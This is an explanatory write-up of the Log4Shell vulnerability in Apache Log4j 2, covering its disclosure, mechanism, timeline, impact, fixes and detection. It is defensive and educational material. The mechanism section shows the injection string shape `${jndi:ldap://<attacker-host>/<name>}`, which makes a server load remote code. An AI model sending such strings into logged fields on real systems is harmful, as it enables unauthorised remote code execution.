# Log4Shell

Apache Log4j 2 evaluated lookup expressions inside logged text, so one logged string such as a User-Agent header could make a Java server fetch and run code from a remote server. CVSS 10.0, in software almost everywhere.

## Affected

Apache log4j-core 2.0-beta9 through 2.14.1 (the Apache advisory lists the exact ranges); log4j-api alone and Log4j 1 without a JMSAppender were not affected by CVE-2021-44228.

## Story

Log4j is a popular open-source logging library for Java that developers have embedded in thousands of other software packages. Developers call it to write lines like "login failed for user X", and it is embedded, often several dependencies deep, in servers, desktop apps, cloud services and appliances.

On 24 November 2021 Chen Zhaojun of the Alibaba Cloud Security team emailed the Apache Software Foundation (ASF) about a flaw in Log4j's JNDI lookup feature, with a proof of concept. ASF worked on a fix in public pull requests and tagged a 2.15.0 release candidate on 6 December. On 9 December the reporter told ASF the bug was being discussed on WeChat; reports of exploitation followed on Twitter, and ASF released 2.15.0 and published CVE-2021-44228 on 10 December, ahead of plan. NVD scored it 10.0, the maximum.

The next weeks were a scramble. Researchers found that the first fix was incomplete in some configurations, and three more CVEs and three more releases followed before the end of the year. The US Cyber Safety Review Board later called Log4j an "endemic vulnerability" that will stay in systems for a decade or longer, and recorded one federal cabinet department spending 33,000 hours on its response.

## How it worked

Log4j 2 supports **lookups**: expressions of the form `${prefix:name}` that it replaces with a value when it formats a log line, for example `${java:version}`. In 2013, release 2.0-beta9 added a `jndi` lookup (LOG4J2-313). **JNDI**, the Java Naming and Directory Interface, lets a Java program fetch an object from a directory service such as LDAP, and the directory can be any server on the network.

Before 2.15.0, Log4j resolved lookups not only in its configuration but also inside the message being logged and its parameters. So if an application logged any text an outsider controlled, such as a User-Agent header, a username or a form field, a string shaped like `${jndi:ldap://<attacker-host>/<name>}` made Log4j contact that host over LDAP. Through JNDI, the response could point the Java runtime at code to load, and that code then ran inside the application. NVD's description: an attacker who controls log messages or parameters "can execute arbitrary code loaded from LDAP servers". The underlying JNDI injection technique had been presented at Black Hat USA 2016.

Two things made it so widespread. The string did not have to reach an Internet-facing Java app directly: Cloudflare noted it could travel through other systems and be logged hours or days later by a back-end job. And Log4j sat deep in dependency trees, so many teams did not know they shipped it. NVD assigns expression language injection (CWE-917); Apache, the CVE numbering authority, lists improper input validation (CWE-20) among its weaknesses.

## Timeline

- 2013-07: LOG4J2-313 adds the JNDI Lookup plugin; it ships in Log4j 2.0-beta9.
- 2016-08: Alvaro Munoz and Oleksandr Mirosh present JNDI injection to remote code execution at Black Hat USA.
- 2021-11-24: Chen Zhaojun of Alibaba Cloud Security reports the vulnerability to the Apache Software Foundation.
- 2021-12-01: Earliest known exploitation activity, assessed by the CSRB as consistent with testing of the reporter's proof of concept.
- 2021-12-06: ASF tags the log4j-2.15.0-rc1 release candidate, without a security advisory.
- 2021-12-09: The vulnerability becomes public; exploitation reports spread.
- 2021-12-10: Log4j 2.15.0 is released publicly and CVE-2021-44228 published; CISA issues a statement; NVD scores it 10.0.
- 2021-12-13: Log4j 2.16.0 removes message lookups and disables JNDI by default.
- 2021-12-14: CVE-2021-45046: the 2.15.0 fix is incomplete in certain non-default configurations using Thread Context lookups.
- 2021-12-17: Log4j 2.17.0 fixes CVE-2021-45105 (infinite recursion in lookups) and limits JNDI to the java protocol.
- 2021-12-27: Log4j 2.17.1 fixes CVE-2021-44832, a JDBC appender issue that needs write access to the logging configuration.
- 2022-07-11: The Cyber Safety Review Board publishes its review and calls Log4j an endemic vulnerability.

## Impact

Google's Open Source Insights team found that, as of 16 December 2021, 35,863 Java artifacts on Maven Central depended on affected Log4j code, more than 8% of all packages there. For over 80% of them the dependency was more than one level deep, with a majority affected five levels down, which is why fixing took so long.

Exploitation started fast. The CSRB cites Cloudflare observing 400 exploitation attempts per second five days after disclosure, and notes that scanning by researchers was hard to tell apart from attacks. Yet the Board also found exploitation lower than many experts predicted, and was not aware of significant Log4j-based attacks on critical infrastructure at the time of writing. The larger cost was the response itself: finding every copy of Log4j, patching it repeatedly as new CVEs landed, and the burnout that followed.

## Fix

Upgrade log4j-core. CISA's latest guidance was 2.17.1 for Java 8 and later, 2.12.4 for Java 7 and 2.3.2 for Java 6. The release sequence matters: 2.15.0 disabled message lookups by default and restricted JNDI, 2.16.0 removed message lookups and turned JNDI off, 2.17.0 stopped recursive lookup evaluation and allowed only the java protocol, and 2.17.1 fixed the JDBC appender.

Where an upgrade was not possible, Apache's 2.15.0 notes listed interim mitigations such as the `log4j2.formatMsgNoLookups` setting or removing the `JndiLookup` class from the jar. CVE-2021-45046 showed that the 2.15.0 change did not cover every configuration, and CISA advised patching over mitigation wherever an update existed. Vendors had to ship updates for products that embedded Log4j, and their customers then had to apply them.

## Detection

Finding exposure was the hard part. CISA advised scanning both networks and hosts, using file system scanners that look for vulnerable Log4j files, and comparing installed software against its community list of affected products. A software bill of materials (SBOM) answers "where do we run Log4j?" in minutes instead of weeks.

For attacks, defenders searched logs for lookup strings in request fields, keeping in mind that attackers kept changing them, and watched for servers opening unexpected outbound LDAP connections, the step the attack depends on. WAF rules that blocked jndi lookups bought time, and Cloudflare kept refining theirs as payloads changed. CISA pointed to community detection rules and file hashes, and noted that log files for affected services contain user-controlled strings, so they may be worth reviewing for compromise.

## Lessons

- Never let data become code: a logging call should treat its arguments as text, not as expressions to evaluate.
- Features that reach out to the network from inside a library deserve a default of off.
- Know what you ship. Transitive dependencies are your code too, and an SBOM is how you find them quickly.
- Egress filtering is a real control: a server that cannot open outbound LDAP connections breaks this whole chain.
- The first fix is often incomplete. Plan for follow-up releases and keep the upgrade path cheap.

## Sources

- [Apache Log4j Security Vulnerabilities](https://logging.apache.org/log4j/2.x/security.html)
- [Apache Log4j 2 release notes (2.15.0 to 2.17.1)](https://logging.apache.org/log4j/2.x/release-notes.html)
- [NVD: CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)
- [CISA: Apache Log4j Vulnerability Guidance](https://www.cisa.gov/news-events/news/apache-log4j-vulnerability-guidance)
- [Cloudflare (John Graham-Cumming): Inside the Log4j2 vulnerability](https://blog.cloudflare.com/inside-the-log4j2-vulnerability-cve-2021-44228/)
- [Google Open Source Insights: Understanding the Impact of Apache Log4j Vulnerability](https://security.googleblog.com/2021/12/understanding-impact-of-apache-log4j.html)
- [Cyber Safety Review Board: Review of the December 2021 Log4j Event](https://www.cisa.gov/sites/default/files/publications/CSRB-Report-on-Log4-July-11-2022_508.pdf)
- [Munoz and Mirosh, A Journey From JNDI/LDAP Manipulation To RCE (Black Hat USA 2016)](https://www.blackhat.com/docs/us-16/materials/us-16-Munoz-A-Journey-From-JNDI-LDAP-Manipulation-To-RCE.pdf)
